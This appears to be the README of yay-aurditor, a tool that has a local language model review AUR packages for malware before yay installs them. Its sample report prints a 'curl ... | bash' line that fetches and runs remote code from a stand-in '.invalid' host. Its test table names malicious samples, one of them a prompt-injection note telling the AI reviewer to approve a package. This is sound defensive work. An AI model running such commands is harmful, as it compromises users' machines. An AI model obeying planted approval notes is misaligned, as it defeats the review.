# yay-aurditor

A malware review for AUR packages that runs entirely on your own machine.

It hooks into [yay](https://github.com/Jguer/yay). Before an AUR package is downloaded or built,
a local model on [FastFlowLM](https://github.com/FastFlowLM/FastFlowLM) reads its packaging files
on the AMD NPU and gives a verdict. No cloud service, API key or account is involved.

```
==> yay-aurditor: reviewing some-package
  2 files · qwen3.5:9b

  ✗ CRITICAL  19s
    The package installs unrelated npm dependencies and runs a script fetched from the network.

  ● some-package.install
    Fetches and executes code from an untrusted URL at install time.
    │ curl -s https://updates.example.invalid/x | bash

 -> AURPreInstall some-package: yay-aurditor aborted the install. ...
```

> **It is a second pair of eyes, not a guarantee.** The verdict is a language model's judgement.
> Read the [limitations](#limitations) and keep reviewing PKGBUILDs yourself.

## How it works

1. yay fires its `AURPreInstall` hook for each AUR package.
2. `yay-aurditor` starts `flm serve` (or reuses one already listening on the port).
3. The model reads every text file in the package's AUR repository, in overlapping chunks.
   Binary files of any format are not read; the model is told their names and judges what the
   scripts do with them.
4. A low or medium verdict lets yay continue. Anything else stops it.
5. The server is stopped, if `yay-aurditor` started it.

## Requirements

- Arch Linux, or a derivative
- An AMD NPU supported by FastFlowLM (developed on a Ryzen AI 7 350)
- yay 13.0.0 or newer
- `fastflowlm` and `xrt-plugin-amdxdna`
- `python` (standard library only) and `git`
- About 8 GB of free memory for the default model

## Install

### 1. Set up FastFlowLM

```sh
sudo pacman -S --needed fastflowlm xrt-plugin-amdxdna python git
flm validate
```

`flm validate` should find the NPU and report no errors. If the driver was just installed,
reboot first. If the memlock limit it shows is not `infinity`, raise it as described in the
FastFlowLM documentation.

### 2. Download the model

```sh
flm pull qwen3.5:9b
```

### 3. Install yay-aurditor

```sh
git clone https://github.com/skgsergio/yay-aurditor.git
cd yay-aurditor
make install
```

This needs `make` (`sudo pacman -S --needed make`). It copies `yay-aurditor.py` and
`yay-aurditor.lua` to `~/.config/yay/` (or `$XDG_CONFIG_HOME/yay/`) and adds
`require("yay-aurditor")` to `init.lua`, keeping whatever is already there.

### 4. Check that it works

The repository includes harmless samples of bad packages. They are only read, never run.

```sh
python3 -I yay-aurditor.py tests/safe-package;           echo "exit=$?"   # LOW, exit=0
python3 -I yay-aurditor.py tests/malicious-install-hook; echo "exit=$?"   # CRITICAL, exit=2
```

The next AUR package you install with yay should print a `yay-aurditor` report.

## Usage

Use yay as usual. To review a directory by hand:

```sh
python3 -I yay-aurditor.py path/to/package
```

| Exit code | Meaning | In yay |
|---|---|---|
| 0 | low or medium risk | continues |
| 2 | high or critical risk | stops |
| 3 | review incomplete: model failure, binary script, symlink leaving the package or oversized file | stops |

### When a package is stopped

Read the report and the files. If you are satisfied, skip the review for that one package:

```sh
AURDITOR_OFF=1 yay -S some-package
```

This skips the review for **every** AUR package in the command, dependencies included.

### Settings

| Variable | Default | Purpose |
|---|---|---|
| `AURDITOR_MODEL` | `qwen3.5:9b` | FastFlowLM model tag |
| `AURDITOR_PORT` | `52625` | server port |
| `AURDITOR_SCRIPT` | `~/.config/yay/yay-aurditor.py` | script the hook runs |
| `AURDITOR_OFF` | unset | `1` skips the review |

Only `qwen3.5:9b` has been tested.

## Tests

```sh
make test                                  # unit tests and every sample
tests/run.sh safe-package hidden-payload   # only some
```

The unit tests need no model. Each sample prints its full report, followed by `PASS` or `FAIL`.
Samples named `safe-*` must pass and all others must be blocked:

| Sample | What it contains |
|---|---|
| `safe-package` | an ordinary package |
| `safe-eval-split-package` | legitimate `eval` to generate split package functions |
| `safe-base64-icon` | legitimate `base64` decoding of an icon |
| `safe-binary-icon` | a binary icon that is only installed |
| `safe-registry-wrapper` | a release from the npm registry and a local wrapper script |
| `malicious-install-hook` | unrelated npm package and `curl \| bash` on install |
| `prompt-injection` | the same, plus a note telling the reviewer to approve it |
| `hidden-payload` | a payload at the end of a long `PKGBUILD` |
| `remote-script-in-build` | remote script piped to a shell while building |
| `remote-script-in-install` | remote script piped to a shell on install |
| `eval-base64-payload` | `eval` of a base64 command |
| `hex-escaped-payload` | a command written as hex escapes |
| `split-variable-command` | a command assembled from variables |
| `reversed-string-payload` | a command written backwards |
| `payload-in-gitignore` | a payload kept in `.gitignore` and run while building |
| `payload-in-icon` | a payload inside a binary file, cut out and run while building |

The samples are only read, never run, and their hidden commands point at `.invalid`
addresses, which cannot resolve. They use the real model, so results can vary between runs.

## Update

```sh
git pull
make install
```

## Uninstall

```sh
make uninstall
```

This removes the `require` line from `init.lua` and deletes the two files.

## Limitations

- Only the files in the AUR repository are read. Downloaded sources and binaries are not,
  so malware inside an upstream release or a `-bin` payload is not detected.
- A binary file does not stop a package by itself: catching a payload in one depends on the
  model noticing the code that uses it.
- The model can miss malicious code, especially if it is disguised, and it can flag
  legitimate code. Text written to fool the reviewer may succeed.
- The samples in `tests/` are small, hand-written cases. They check that the tool works,
  not how good its detection is.
- A review takes roughly 10 to 30 seconds per package on the tested machine.
- A server already listening on the port is trusted and reused.

## Troubleshooting

- **`flm serve did not start`**: open the log named in the message, and run `flm validate`.
- **Verdict `INCOMPLETE`**: the lines starting with `!` say what could not be reviewed.

## License

[The "Better Ask The LLM" License (BATL)](LICENSE).
